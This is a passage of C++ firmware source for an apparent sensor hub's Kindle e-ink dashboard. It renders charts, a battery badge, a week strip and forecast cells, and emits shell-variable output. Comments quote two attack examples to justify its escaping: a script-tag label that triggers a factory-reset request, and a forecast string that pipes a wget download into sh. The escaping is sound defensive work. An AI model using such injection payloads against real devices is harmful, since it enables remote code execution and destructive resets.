    fmtInt(buf, n, v);
}

static bool kdChartWantsFine(const TrendRing::Hour* tOut, const TrendRing::Hour* tIn,
                             bool haveOut, bool haveIn) {
    int n = 0;
    for (int i = 0; i < TrendRing::HOURS; i++)
        if ((haveOut && tOut[i].count) || (haveIn && tIn[i].count)) n++;
    return n <= KD_CHART_FINE_HOURS;
}

/// Replace the hourly buckets with the five-minute ones, when the chart wants
/// them. A single point draws nothing — no segment, no band — so until a
/// second bucket has a reading the chart is the empty one, with its note:
/// which is five minutes after the first reading.
static void kdChartUseFine(uint32_t now, const KdChartPick& pk,
                           TrendRing::Hour* tOut, TrendRing::Hour* tIn,
                           bool haveOut, bool haveIn) {
    if (haveOut) trendRing.recent(pk.id[0], pk.metric[0], now, tOut);
    if (haveIn)  trendRing.recent(pk.id[1], pk.metric[1], now, tIn);
    int most = 0;
    for (int s = 0; s < 2; s++) {
        const TrendRing::Hour* h = s ? tIn : tOut;
        if (!(s ? haveIn : haveOut)) continue;
        int n = 0;
        for (int i = 0; i < TrendRing::HOURS; i++) if (h[i].count) n++;
        if (n > most) most = n;
    }
    if (most < 2) {
        memset(tOut, 0, sizeof(TrendRing::Hour) * TrendRing::HOURS);
        memset(tIn,  0, sizeof(TrendRing::Hour) * TrendRing::HOURS);
    }
}

/// The label under point i of the chart: "-23h" hourly, "-115m" fine.
static void kdChartTick(char* buf, size_t n, int i, bool fine) {
    const int back = TrendRing::HOURS - 1 - i;
    if (fine) snprintf(buf, n, "-%dm", back * (int)(TrendRing::FINE_S / 60));
    else      snprintf(buf, n, "-%dh", back);
}

/// <line class="cls" x1 y1 x2 y2/> — the chart's rules.
static void kdSvgLine(String& out, const char* cls, int x1, int y1, int x2, int y2) {
    out += F("<line class=\""); out += cls;
    out += F("\" x1=\""); out += x1; out += F("\" y1=\""); out += y1;
    out += F("\" x2=\""); out += x2; out += F("\" y2=\""); out += y2; out += F("\"/>");
}

static void appendChart(String& out,
                        const TrendRing::Hour* a, const TrendRing::Hour* b,
                        bool haveA, bool haveB, int CHART_H, int chartW,
                        bool fine, const KdChartPick& pk) {
    // The second line on its own scale only when it has one to show.
    const bool own = pk.own && haveB;
    float lo = 1e9f, hi = -1e9f, span, loB = 1e9f, hiB = -1e9f, spanB;
    chartRange(a, haveA, lo, hi);
    chartRange(b, haveB, loB, hiB);
    if (!own) chartRange(b, haveB, lo, hi);
    // NOTHING RECORDED YET STILL GETS A CHART: the grid and the hour axis,
    // with no scale down the side and the sentence inside the plot. The
    // section used to collapse to a line of text, so the page changed shape
    // the first hour a reading arrived; now it is the same page, filling in.
    const bool emptyA = lo > hi;   // both lines' range, when they share one
    const bool empty  = emptyA && loB > hiB;
    const bool emptyB = !own || loB > hiB;
    chartScale(lo, hi, span);
    chartScale(loB, hiB, spanB);
    if (!own) { loB = lo; hiB = hi; spanB = span; }
    if (empty) haveA = haveB = false;

    const int L = kdPx(40), R = chartW - kdPx(own ? 40 : 4), T = kdPx(10), B = CHART_H - kdPx(26);
    const float dx = (float)(R - L) / (float)(TrendRing::HOURS - 1);

    // Local lambdas would be tidier, but this file targets a toolchain shared
    // with the 4 MB C3 build and plain helpers keep the generated code small.
    #define KD_X(i)   (L + (int)(dx * (float)(i)))
    #define KD_Y(v)   (T + (int)((hi - (v)) / span * (float)(B - T)))
    #define KD_YB(v)  (T + (int)((hiB - (v)) / spanB * (float)(B - T)))

    out += F("<svg class=\"chart\" width=\""); out += chartW;
    out += F("\" height=\""); out += CHART_H;
    out += F("\" viewBox=\"0 0 "); out += chartW; out += ' '; out += CHART_H;
    out += F("\">");

    // Three-hourly verticals, drawn first so the band and lines cover them.
    // They are the ruler that lets the eye carry a point on the curve down to
    // the hour axis, which six-hourly labels alone do not: between two labels
    // there was nothing to count against. Lighter than the horizontals on
    // purpose — this is scaffolding, not data.
    for (int i = 0; i < TrendRing::HOURS; i += 3) {
        kdSvgLine(out, "vgrid", KD_X(i), T, KD_X(i), B);
    }
    // 24 hours is not a multiple of 3 from the right-hand end, and "now" is
    // the one hour always worth a line of its own.
    kdSvgLine(out, "vgrid", KD_X(TrendRing::HOURS - 1), T, KD_X(TrendRing::HOURS - 1), B);

    // Five horizontal rules, the lowest doubling as the baseline. Three
    // made the scale too coarse to read a couple of degrees off.
    for (int k = 0; k <= 4; k++) {
        const float v = hi - span * (float)k / 4.0f;
        const int   y = T + (int)((float)(B - T) * (float)k / 4.0f);
        kdSvgLine(out, k == 4 ? "base" : "grid", L, y, R, y);
        char lbl[12];
        // The second line's own values down the right, in its grey.
        if (!emptyB) {
            kdChartAxisLabel(lbl, sizeof(lbl), hiB - spanB * (float)k / 4.0f, pk, 1);
            out += F("<text class=\"ax\" x=\""); out += R + kdPx(7);
            out += F("\" y=\""); out += y + kdPx(4);
            out += F("\">"); out += lbl; out += F("</text>");
        }
        if (emptyA) continue;
        kdChartAxisLabel(lbl, sizeof(lbl), v, pk, 0);
        out += F("<text class=\"ax\" x=\""); out += L - kdPx(7);
        out += F("\" y=\""); out += y + kdPx(4);
        out += F("\" text-anchor=\"end\">"); out += lbl; out += F("</text>");
    }

    // Outdoor min/max band, one polygon per contiguous run of live hours.
    if (haveA) {
        int i = 0;
        while (i < TrendRing::HOURS) {
            if (a[i].count == 0) { i++; continue; }
            int j = i;
            while (j + 1 < TrendRing::HOURS && a[j + 1].count) j++;
            if (j > i) {                      // a single hour has no width to fill
                String d;
                for (int k = i; k <= j; k++) {
                    d += (k == i) ? 'M' : 'L';
                    d += KD_X(k); d += ' '; d += KD_Y(a[k].max); d += ' ';
                }
                for (int k = j; k >= i; k--) {
                    d += 'L'; d += KD_X(k); d += ' '; d += KD_Y(a[k].min); d += ' ';
                }
                d += 'Z';
                out += F("<path class=\"band\" d=\""); out += d; out += F("\"/>");
            }
            i = j + 1;
        }
    }

    // The limit of a firing alert, dashed, where the scale reaches it.
    for (int k = 0; k < 2; k++) {
        const int y = k ? (haveB ? chartLimitY(pk.limit[1], loB, hiB, T, B) : -1)
                        : chartLimitY(pk.limit[0], lo, hi, T, B);
        if (y >= 0) kdSvgLine(out, "alr", L, y, R, y);
    }

    // Mean lines on top of the band.
    for (int sIdx = 0; sIdx < 2; sIdx++) {
        const TrendRing::Hour* h = sIdx ? b : a;
        if (!(sIdx ? haveB : haveA)) continue;
        String d;
        bool pen = false;
        for (int i = 0; i < TrendRing::HOURS; i++) {
            if (h[i].count == 0) { pen = false; continue; }
            d += pen ? 'L' : 'M';
            const float m = h[i].sum / h[i].count;
            d += KD_X(i); d += ' '; d += sIdx ? KD_YB(m) : KD_Y(m); d += ' ';
            pen = true;
        }
        if (d.length()) {
            out += F("<path class=\""); out += (sIdx ? "l-in" : "l-out");
            out += F("\" d=\""); out += d; out += F("\"/>");
        }
    }

    for (int i = 0; i < TrendRing::HOURS; i += 6) {
        out += F("<text class=\"ax\" x=\""); out += KD_X(i);
        out += F("\" y=\""); out += CHART_H - kdPx(8);
        out += F("\" text-anchor=\"middle\">");
        char tick[12]; kdChartTick(tick, sizeof(tick), i, fine);
        out += tick;
        out += F("</text>");
    }
    // The right-hand edge is now, and the stride above never lands on it.
    // Leaving it bare made the axis read as if it stopped five hours ago.
    out += F("<text class=\"ax\" x=\""); out += KD_X(TrendRing::HOURS - 1);
    out += F("\" y=\""); out += CHART_H - kdPx(8);
    out += F("\" text-anchor=\"end\">");
    out += kdT("now", "сега");
    out += F("</text>");

    if (empty) {
        out += F("<text class=\"ax\" x=\""); out += (L + R) / 2;
        out += F("\" y=\""); out += (T + B) / 2 + kdPx(4);
        out += F("\" text-anchor=\"middle\">");
        out += kdT("The record fills as readings arrive.",
                   "Записът се попълва с постъпването на данни.");
        out += F("</text>");
    }

    #undef KD_X
    #undef KD_Y
    #undef KD_YB
    out += F("</svg>");
}

// One legend swatch. It has to be drawn with the same stroke as the line it
// stands for — .l-out #000/3, .l-in #777/2 dashed — or the key describes a
// chart the reader is not looking at, which is exactly what it did before.
// Emitted rather than written as a literal so it scales with the page.
static void appendKeySwatch(String& out, const char* colour, int width, bool dashed) {
    out += F("<svg width=\"");  out += kdPx(26);
    out += F("\" height=\"");   out += kdPx(9);
    out += F("\"><line x1=\"0\" y1=\""); out += kdPx(5);
    out += F("\" x2=\"");       out += kdPx(26);
    out += F("\" y2=\"");       out += kdPx(5);
    out += F("\" stroke=\"");   out += colour;
    out += F("\" stroke-width=\""); out += kdPx(width);
    if (dashed) {
        out += F("\" stroke-dasharray=\""); out += kdPx(7);
        out += ' ';                         out += kdPx(5);
    }
    out += F("\"/></svg>");
}

// The battery warning badge.
//
// WHERE, AND WHY THERE
// --------------------
// Top right of the outdoor block, level with its label, in the only piece of
// empty space on the page — right of the humidity figure and left of the
// column rule. Everything else here is a measurement; the one thing that is
// not competes with nothing.
//
// DRAWN, NOT TYPED
// ----------------
// Inline SVG rather than a character. The reader's font is whatever the device
// firmware ships and its coverage varies; a glyph that renders as a box is
// worse than no warning at all, because it reads as a rendering fault rather
// than as a low battery. Every stroke here is a path, so it looks the same on
// every firmware.
//
// A DARK FILL AND A HOLE THROUGH IT
// ---------------------------------
// The panel is greyscale and the page is otherwise light, so a solid black
// plate is the only thing on it that reads as an alarm at arm's length. The
// battery outline and the exclamation are cut OUT of it in white rather than
// drawn on top: on a screen with no colour, inverted is the loudest a small
// mark gets.
/// One of the badge's rects: `rx` rounds it, `white` fills it #fff, else #000.
static void kdSvgRect(String& out, int x, int y, int w, int h, bool white, int rx = 0) {
    out += F("<rect x=\""); out += x;
    out += F("\" y=\"");      out += y;
    out += F("\" width=\"");  out += w;
    out += F("\" height=\""); out += h;
    if (rx) { out += F("\" rx=\""); out += rx; }
    out += white ? F("\" fill=\"#fff\"/>") : F("\" fill=\"#000\"/>");
}

static void appendBatteryBadge(String& out) {
    const int w = kdPx(46), h = kdPx(22);

    out += F("<svg class=\"bw\" width=\""); out += w;
    out += F("\" height=\"");                 out += h;
    out += F("\" viewBox=\"0 0 ");            out += w;
    out += ' ';                               out += h;
    out += F("\">");

    // The plate.
    kdSvgRect(out, 0, 0, w, h, false, kdPx(3));

    // Battery body, knocked through in white: a filled shell with the inside
    // punched back to black, which is a stroke drawn as two rects because an
    // e-ink panel renders a 1 px stroke unevenly at this size.
    const int bx = kdPx(7), by = kdPx(6), bw = kdPx(24), bh = kdPx(10), t2 = kdPx(2);
    kdSvgRect(out, bx, by, bw, bh, true);
    kdSvgRect(out, bx + t2, by + t2, bw - 2 * t2, bh - 2 * t2, false);

    // The terminal nub.
    kdSvgRect(out, bx + bw, by + kdPx(3), kdPx(3), bh - kdPx(6), true);

    // The exclamation, to the right of the cell. Two marks and a gap, so it
    // survives being scaled down with KINDLE_PAGE_W.
    const int ex = kdPx(38);
    kdSvgRect(out, ex, kdPx(5), kdPx(3), kdPx(8), true);
    kdSvgRect(out, ex, kdPx(15), kdPx(3), kdPx(3), true);

    out += F("</svg>");
}

/// Whether any battery node is low enough to warrant the badge.
///
/// One place, so the renderer and the web interface cannot disagree about what
/// counts as a warning: both ask the same espnowAnyBatteryWarn(), which is
/// batteryShouldWarn() over the same history. A build without the radio has no
/// battery nodes and no badge.
static bool batteryWarningActive() {
#ifdef FEATURE_ESPNOW_INGEST
    return espnowAnyBatteryWarn();
#else
    return false;
#endif
}

// Smallest and largest hourly extreme across the window, for the caption.
static bool windowExtremes(const TrendRing::Hour* h, float& mn, float& mx) {
    mn = 1e9f; mx = -1e9f;
    for (int i = 0; i < TrendRing::HOURS; i++) {
        if (!h[i].count) continue;
        if (h[i].min < mn) mn = h[i].min;
        if (h[i].max > mx) mx = h[i].max;
    }
    return mn <= mx;
}

// "4 min" / "3 h" — an age the reader can judge without doing arithmetic
// against a clock they may not be able to see.
static void appendAge(String& out, uint32_t ts, uint32_t now) {
    if (ts == 0 || now <= ts) return;
    const uint32_t mins = (now - ts) / 60u;
    if (mins < 2) return;                       // fresh; saying so is noise
    out += F(" &middot; ");
    if (mins < 60) { out += mins;        out += kdT(" min old", " мин"); }
    else           { out += (mins / 60); out += kdT(" h old",   " ч");   }
}

// Text into HTML.
//
// EVERY STRING ON THIS PAGE USED TO BE A LITERAL. Slot labels are the first
// that a person types, and they arrive through POST /api/kindle/slots, are
// stored, and are rendered back on a page served without authentication — the
// exact shape of a stored cross-site scripting bug. A label of
// `<script>fetch('/api/factory_reset',{method:'POST'})</script>` would run in
// the browser of whoever opened the dashboard.
//
// The reader itself is a 2014 browser that would probably not manage the
// attack, but /kindle is reachable from any browser on the network, and "the
// intended client is too old to be exploited" is not a security property.
static void appendEscaped(String& out, const char* s) {
    if (!s) return;
    for (const char* q = s; *q; q++) {
        switch (*q) {
            case '&':  out += F("&amp;");  break;
            case '<':  out += F("&lt;");   break;
            case '>':  out += F("&gt;");   break;
            case '"':  out += F("&quot;"); break;
            case '\'': out += F("&#39;");  break;
            default:   out += *q;          break;
        }
    }
}


/// Noon of the day `off` days from the one in `today`. BY THE CALENDAR, not by
/// 86400 seconds: a day is 23 or 25 hours long twice a year, and late in the
/// evening of that week a date came out one off. mktime() carries month and
/// year ends.
static time_t kdDayAt(const struct tm& today, int off) {
    struct tm d = today;
    d.tm_mday += off;
    d.tm_hour = 12;
    d.tm_min = d.tm_sec = 0;
    d.tm_isdst = -1;
    return mktime(&d);
}

// ---------------------------------------------------------------------------
// Week strip
// ---------------------------------------------------------------------------
// The current week with today inverted. It fills the foot of the page, which
// was empty at 695 of 800 px, and answers the question an e-ink panel on a
// shelf is otherwise bad at: what day is it.
//
// Monday-first, the local convention. tm_wday counts from Sunday, so the
// shift is (wday + 6) % 7 rather than wday itself — getting that backwards
// puts today in the wrong column on Sundays only, which is exactly the sort
// of bug that survives a casual look.
static void appendWeek(String& out, uint32_t now, bool rule = true) {
    if (now < 1000000000u) return;

    const time_t t = (time_t)now;
    struct tm tmv;
    if (localtime_r(&t, &tmv) == nullptr) return;

    const int todayIdx = (tmv.tm_wday + 6) % 7;      // 0 = Monday

    // The month, set as a section heading like the two above it. The day
    // numbers alone say which day it is but not which month, which the
    // masthead used to answer.
    //
    // A week can straddle two months, and then one name is a lie about half
    // the row — so name both. Taken from Monday and Sunday rather than from
    // today, since today may be either side of the boundary.
    struct tm mv, sv;
    const time_t monday = kdDayAt(tmv, -todayIdx);
    const time_t sunday = kdDayAt(tmv, 6 - todayIdx);
    if (localtime_r(&monday, &mv) != nullptr && localtime_r(&sunday, &sv) != nullptr) {
        // Beside the clock on the landscape page, with nothing over it to
        // separate it from.
        if (rule) out += F("<div class=\"rule\"></div>");
        out += F("<div class=\"sec sec-wk\">");
        out += kdMonth(mv.tm_mon);
        if (sv.tm_mon != mv.tm_mon) {
            out += F(" &ndash; ");
            out += kdMonth(sv.tm_mon);
        }
        out += F("</div>");
    } else if (rule) {
        out += F("<div class=\"rule\"></div>");
    }

    out += F("<table class=\"wk\"><tr>");
    for (int i = 0; i < 7; i++) {
        const time_t day = kdDayAt(tmv, i - todayIdx);
        struct tm dv;
        if (localtime_r(&day, &dv) == nullptr) continue;
        out += F("<td class=\"");
        if (i == todayIdx)   out += F("wd wd-now");
        else if (i >= 5)     out += F("wd wd-we");   // Sat, Sun
        else                 out += F("wd");
        out += F("\"><div class=\"wd-n\">");
        out += kdWeekdayShort(i);
        out += F("</div><div class=\"wd-d\">");
        out += dv.tm_mday;
        out += F("</div></td>");
    }
    out += F("</tr></table>");
}

/// Whether the week strip holds the forecast, and where today is in `fc`'s
/// days: -1 for the calendar. The reader asked for it, the strip is on the
/// page, and there is a fresh forecast whose first or second day is today —
/// the second once a forecast fetched before midnight is read after it, when
/// its first day is yesterday. Otherwise it is the calendar, as it always was:
/// a strip of empty cells would say less than the dates do.
#ifdef MODULE_FORECAST_ENABLED
static int kdWeekFcStart(const KindleConfig& k, const ForecastModule::Data& fc,
                         uint32_t now) {
    if (!kdWeekForecast(k) || !(k.showFlags & KSHOW_WEEK)) return -1;
    if (!fc.valid || !fc.fetchedAt || now < fc.fetchedAt ||
        now - fc.fetchedAt > KD_FORECAST_STALE_S) return -1;
    const time_t t = (time_t)now;
    struct tm tmv;
    if (now < 1000000000u || localtime_r(&t, &tmv) == nullptr) return -1;
    for (int i = 0; i < 2; i++)
        if (fc.days[i].valid && fc.days[i].wday == tmv.tm_wday) return i;
    return -1;
}

/// The same, read off a snapshot of its own — for the outlook band, which
/// steps through the hours whenever the strip holds the days.
static bool kdWeekFcOn(const KindleConfig& k, uint32_t now) {
    return kdWeekFcStart(k, forecastModule.snapshot(), now) >= 0;
}

/// The week strip holding the forecast: tomorrow and the six days after it,
/// each cell its weekday, the condition and the high over the low. Not today:
/// the headline above already says what today is doing, and a cell repeating
/// it was a day of outlook given away. So no cell is marked either; the
/// weekend is shaded darker, as in the calendar. The cells
/// are one height with the calendar's, month heading included, so nothing
/// else on the page moves when the reader switches between them.
static void appendWeekFc(String& out, const ForecastModule::Data& fc, int start,
                         uint32_t now, bool rule) {
    static const ForecastModule::Period none;
    // A day the provider did not reach still carries its weekday, as on the
    // panel; the name is worked out from today when there is one.
    const time_t t = (time_t)now;
    struct tm tmv;
    const bool haveDay = now > 1000000000u && localtime_r(&t, &tmv) != nullptr;
    if (rule) out += F("<div class=\"rule\"></div>");
    out += F("<table class=\"wk wf\"><tr>");
    for (int i = 0; i < ForecastModule::WEEK_N; i++) {
        const int di = start + 1 + i;              // tomorrow onwards
        const ForecastModule::Period& d =
            di < ForecastModule::DAYS_N ? fc.days[di] : none;
        // The weekend darker, as in the calendar: by the day's own weekday,
        // or worked out from today for a day the provider did not reach.
        const int wd = d.valid && d.wday >= 0 ? d.wday
                     : (haveDay ? (tmv.tm_wday + i + 1) % 7 : -1);
        out += (wd == 0 || wd == 6) ? F("<td class=\"wd wd-we\">") : F("<td class=\"wd\">");
        out += F("<div class=\"wd-n\">");
        out += d.valid ? forecastPeriodLabel(d)
                       : (haveDay ? kdWeekdayAhead(tmv.tm_wday, i + 1) : "");
        out += F("</div>");
        if (d.valid) {
            appendWeatherIcon(out, d.code, kdPx(30));
            out += F("<div class=\"wf-t\">");
            out += (int)lroundf(d.tempC);
            out += F("&deg;");
            if (isfinite(d.lowC)) {
                out += F("<span class=\"dim\">/");
                out += (int)lroundf(d.lowC);
                out += F("&deg;</span>");
            }
            out += F("</div>");
        }
        out += F("</td>");
    }
    out += F("</tr></table>");
}
#endif

/// The week strip, whichever it holds.
static void appendWeekStrip(String& out, const KindleConfig& skin, uint32_t now,
                            bool rule = true) {
    #ifdef MODULE_FORECAST_ENABLED
    {
        const ForecastModule::Data fc = forecastModule.snapshot();
        const int start = kdWeekFcStart(skin, fc, now);
        if (start >= 0) { appendWeekFc(out, fc, start, now, rule); return; }
    }
    #endif
    appendWeek(out, now, rule);
}

// ---------------------------------------------------------------------------
// The page
// ---------------------------------------------------------------------------
// Set like a printed almanac rather than a screen UI, because the medium is
// paper in every way that matters: reflective, static, greyscale, redrawn in
// full or not at all. So — rules instead of boxes, letterspaced small caps
// instead of chips, and the reader's own serif faces (Bookerly and Caecilia
// ship on the device) instead of a webfont that would cost bytes to render
// worse.
//
// Nothing here uses flexbox, grid, CSS variables or calc(). A current PQ94WIF
// on firmware 5.16.4 or later would support them; an older one would not, and
// tables with literal pixel values render the same on both. See the header for
// why that trade is made in favour of the old browser.
// The chart itself lives in KindleChartBmp.h — Arduino-free, so the host
// tests can render it and check the bytes. Only the serving is below.

// The image's renderer and the unit it streams under, released together.
struct KdBmp {
    ChartBmpReader rd;
    WebUnit        unit;
    explicit KdBmp(WebUnit&& u) : unit(std::move(u)) {}
};

void handleKindleGraph(AsyncWebServerRequest* req) {
    const KindleConfig skin = config.kindle;
    // As wide as the reader's layout left the chart, when it says: the
    // landscape page's is beside the readings. See LY_GR_W.
    uint16_t askW = 0;
    if (const String* arg = queryArg(req, "w")) {
        const long v = arg->toInt();
        if (v > 0 && v < 4000) askW = (uint16_t)v;
    }
    uint16_t W = ChartBmp::clampW(askW, skin.fbinkResW);
    // As tall as the reader's layout left the chart, when it says — see
    // LY_GR_H in /kindle/data. A reader that does not say gets the fixed
    // image it has always been sent.
    uint16_t askH = 0;
    if (const String* arg = queryArg(req, "h")) {
        const long v = arg->toInt();
        if (v > 0 && v < 4000) askH = (uint16_t)v;
    }
    uint16_t H = ChartBmp::clampH(askH, skin.fbinkResW);
    // The wall page's line behind the headline: as large as the headline's
    // row, which is nothing like the chart's shape — see ChartBmpCtx::lineOnly.
    // Its width is in the chart's range; its height is far less than the
    // chart's least, and the rows are streamed, so any height will do.
    const bool line = queryArg(req, "line") != nullptr;
    // A grid place's line (&z=g1) is a cell wide, far under the chart's least.
    if (line) { H = askH < 16 ? 16 : askH; if (askW) W = (askW < 64 ? 64 : askW > 1000 ? 1000 : askW) & ~7u; }
    uint8_t zi = KZ_COUNT;
    if (const String* arg = queryArg(req, "z")) zi = kdZoneFromKey(arg->c_str());
    const KindleSlot* zs = zi < KZ_COUNT && kdSlots().z[zi].used() ? &kdSlots().z[zi] : nullptr;

    // A shared_ptr, AND THAT IS THE FIX, not a tidier spelling of the same
    // thing. The previous version held raw pointers and deleted them only on
    // the branch that runs when the last byte goes out, so a client that
    // disconnected mid-image leaked the context and the stream state — every
    // time. The client is a ten-year-old reader on wifi fetching this on a
    // timer, which is the population most likely to drop a connection, and
    // ~3 KB a go against this device's free heap is not many aborted requests
    // before it stops serving anything at all. The response object owns the
    // std::function; destroying it — on completion OR on abort — releases this.
    //
    // And a unit of the heap budget for as long as the image streams: the wall
    // page asks for a line per place, all at once, ~4.5 KB each in flight.
    WebUnit unit;
    if (!unit.ok()) { sendBusyResponse(req); return; }
    auto own = std::shared_ptr<KdBmp>(new(std::nothrow) KdBmp(std::move(unit)));
    if (!own) { sendBusyResponse(req); return; }
    ChartBmpReader* st = &own->rd;

    const uint32_t now = (uint32_t)time(nullptr);
    // The desk chart's two lines, as /kindle/data labels them; a line alone
    // is one series — a grid place's own, or the headline's.
    KdChartPick pick;
    kdChartPick(skin, pick);
    if (line) {
        pick.on[1] = false;
        // The headline's own reading, whatever it was set to.
        if (!zs && kdSlots().z[KZ_HERO].used()) zs = &kdSlots().z[KZ_HERO];
        pick.id[0] = zs ? zs->sensorId : outdoorSensorId();
        pick.metric[0] = zs ? zs->metric : "temperature";
    }
    kdChartSeries(pick, now, st->ctx.tOut, st->ctx.tIn, st->ctx.haveOut, st->ctx.haveIn);
    st->ctx.ownB = pick.own && st->ctx.haveIn;
    // The same two hours in five minutes the payload's axis labels describe.
    if (!zs && kdChartWantsFine(st->ctx.tOut, st->ctx.tIn, st->ctx.haveOut, st->ctx.haveIn))
        kdChartUseFine(now, pick, st->ctx.tOut, st->ctx.tIn, st->ctx.haveOut, st->ctx.haveIn);
    st->ctx.lineOnly = line;
    if (!line) {
        kdChartAlerts(pick, now);
        memcpy(st->ctx.limit, pick.limit, sizeof(pick.limit));
    }
    {   // ?inv=1 (not 0): the same line for a black plate.
        const String* inv = queryArg(req, "inv");
        st->ctx.lineInv = line && inv && inv->toInt() != 0;
    }
    st->ctx.init(W, H);
    st->begin();

    // A LENGTHED RESPONSE, NOT A CHUNKED ONE. The size is known before the
    // first byte, and the previous version sent it as Content-Length ON TOP OF
    // Transfer-Encoding: chunked — two framings that contradict each other,
    // where the length given was the unchunked size. A client that believed the
    // header read a truncated BMP; a proxy is entitled to reject the message
    // outright. Announcing the length also lets the reader show progress and
    // skips the per-chunk framing on a slow link.
    AsyncWebServerResponse* resp = req->beginResponse(
        "image/bmp", st->total,
        [own](uint8_t* buffer, size_t maxLen, size_t /*index*/) -> size_t {
            return own->rd.read(buffer, maxLen);
        });

    // beginResponse allocates, and this device runs close enough to its heap
    // limit that "it returned null" is a real branch rather than a formality.
    if (!resp) { sendBusyResponse(req); return; }
    resp->addHeader("Cache-Control", "no-cache");
    req->send(resp);
}

// ---------------------------------------------------------------------------
// The page
// ---------------------------------------------------------------------------


// Emit one KEY="value" line with the value escaped for a POSIX shell.
//
// THE CONSUMER OF THIS FILE IS `.` — kindle/update_dash.sh sources it, as root,
// on a device with no security model to speak of. So every byte on the right of
// the `=` is code unless something makes it data, and one of the values is the
// forecast provider's free-text summary: an upstream API's string, or anything
// that can answer for it on an unencrypted link. A summary of
//
//     "; wget -O - http://x/y | sh; #
//
// is a shell command on the reader, not a weather description.
//
// Backslash-escaping the four characters that keep their meaning inside double
// quotes ("  \  $  `) makes the value inert; control characters are dropped
// outright because a newline would end the assignment whatever is escaped, and
// none of them belong in a label.
static void kdShellVar(Print* s, const char* key, const char* val) {
    s->print(key);
    s->print("=\"");
    for (const char* p = val; p && *p; p++) {
        const unsigned char c = (unsigned char)*p;
        if (c < 0x20 || c == 0x7F) continue;
        if (c == '"' || c == '\\' || c == '$' || c == '`') s->print('\\');
        s->write(c);
    }
    s->print("\"\n");
}

/// The same, for the indexed keys (FC0_LABEL, WK3_NAME…).
/// kdShellVar(), but uppercased first.
///
/// FOR EVERY STRING THE PAGE SETS `text-transform:uppercase` ON. That CSS is
/// the only reason the tables in DashboardStrings.h are lower case, and the
/// panel has no CSS — so it drew "Навън" and "Mon" where the browser drew
/// "НАВЪН" and "MON", from one setting on one device, and most visibly on the
/// two strings a reader typed themselves. The reader's busybox cannot fix it:
/// `tr a-z A-Z` is ASCII-only, which would uppercase "Pressure" and leave
/// "Налягане" exactly as it was.
///
/// 96 bytes because a label is 24 (KindleSlot::label) and Cyrillic is two bytes
/// a letter; kdUpperUtf8() truncates on a character boundary rather than inside
/// one, so a longer string loses whole letters instead of gaining a box glyph.
static void kdShellVarUpper(Print* s, const char* key,
                            const char* val) {
    char up[96];
    kdUpperUtf8(up, sizeof(up), val);
    kdShellVar(s, key, up);
}

static void kdShellVarN(Print* s, const char* fmt, int i, const char* val) {
    char key[24];
    snprintf(key, sizeof(key), fmt, i);
    kdShellVar(s, key, val);
}

/// KEY="G1 G2…": the places in `used`, upper case, in order.
static void kdShellZoneList(Print* s, const char* key,
                            const uint8_t* used, int n) {
    s->print(key);
    s->print("=\"");
    for (int i = 0; i < n; i++) {
        if (i) s->print(' ');
        for (const char* c = kdZoneKey(used[i]); *c; c++)
            s->print((char)((*c >= 'a' && *c <= 'z') ? *c - 32 : *c));
    }
    s->print("\"\n");
}

/// KEY=<number> and a newline, unquoted: the same bytes a printf with "%d"
/// wrote, without a format string per key and a vsnprintf behind each one.
static void kdShellInt(Print* s, const char* key, long v) {
    s->print(key);
    s->print('=');
    s->print(v);
    s->print('\n');
}

/// The same for a measurement: rounded, and empty when there is none.
static void kdShellRound(Print* s, const char* key, float v) {
    if (isfinite(v)) { kdShellInt(s, key, (long)lroundf(v)); return; }
    s->print(key);
    s->print("=\n");
}

/// The same for the unsigned values (%u, %lu) — advance widths, epoch seconds.
static void kdShellUint(Print* s, const char* key, unsigned long v) {
    s->print(key);
    s->print('=');
    s->print(v);
    s->print('\n');
}

// ---------------------------------------------------------------------------
// The eleven places
// ---------------------------------------------------------------------------
/// One resolved place: the reading, formatted, with the label, unit and
/// tendency it will be drawn with. Shared by both renderers so a value cannot
/// be rounded one way on the reader and another in a browser.
struct KdResolved {
    char        text[24];   ///< the number, already at its decimals

    /// A BUFFER, NOT A POINTER, and that is the whole point of it.
    ///
    /// The unit usually comes from kdMetricStyles() and is a string literal, but
    /// for a metric the table does not list — or lists with a null unit, which
    /// is wind, wind_speed, uva, uvb and flow_rate — kdSlotUnit() hands back the
    /// unit the SENSOR reported, and that lives in the `Latest` the resolve loop
    /// declared for one iteration. Storing the pointer meant both renderers read
    /// a popped stack frame: the reading would print with whatever happened to
    /// be at that address, which on a good day is the next place's unit.
    char        unit[12];   ///< sized to match Latest::unit

    const char* label;      ///< into KindleZones or a table literal — both outlive us
    const char* arrow;      ///< a literal from KD_TEND_ARROWS[]
    bool        ok;
    uint32_t    ts;
    uint32_t    age;        ///< seconds, 0 when it cannot be said
    char        alert[12];  ///< "> 25" while an alert on it is firing, or ""
    uint8_t     state;      ///< KdAge. KDA_GONE is drawn as a dash, and `text`
                            ///< is then only what the place is sized by
};

// kdAdvanceMille() — how wide a string comes out, in thousandths of the type
// size — lives in KindleFlow.h now, beside the layout that sizes each reading
// by it.

/// Resolve all eleven places against the live readings.
///
/// ONE CALL, USED BY BOTH RENDERERS. The FBInk page and the HTML one differ in
/// how they DRAW a place and not at all in what is in it, so the visibility
/// rule, the unit conversion, the rounding and the tendency happen here once.
/// Two copies of this would be two chances to show a different number depending
/// on which screen you were looking at.
/// A PLACE KEEPS ITS POSITION WITHOUT A READING, once the reader has set the
/// places up: closing up behind a node that stopped put the indoor temperature
/// where the outdoor one stands, and it read as it. The built-in places still
/// close up — nobody chose those, and a board with no AQI sensor should not
/// draw a dash for one.
static void kdResolveZones(const KindleConfig& skin, KdResolved out[KZ_COUNT], uint32_t now) {
    const KindleZones& zones = kdSlots();
    const bool hold = kdSlotsConfigured();

    for (int i = 0; i < KZ_COUNT; i++) {
        out[i] = KdResolved{};      // zeroes unit[], which is an empty string
        out[i].label = "";
        out[i].arrow = "";

        const KindleSlot& sl = zones.z[i];
        if (!sl.used()) continue;

        uint32_t age;
        Latest rd = slotReading(i, sl, now, age);
        const bool have = rd.ok && isfinite(rd.value);
        if (!have) {
            if (!hold) continue;
            rd = Latest();
            rd.value = 0.0f;
            age = 0;
        }
        out[i].age   = age;
        out[i].state = have ? kdAgeState(out[i].age) : (uint8_t)KDA_GONE;
        const bool gone = out[i].state == KDA_GONE;

        float       v    = gone ? 0.0f : rd.value;
        const char* unit = rd.unit;
        int         dec  = kdSlotDecimals(sl);

        // Pressure is the one metric the reader can re-unit, so it is the one
        // whose stored hPa is not what gets printed.
        if (strcmp(sl.metric, "pressure") == 0) {
            v    = kdPressureValue(v, skin.pressureUnit);
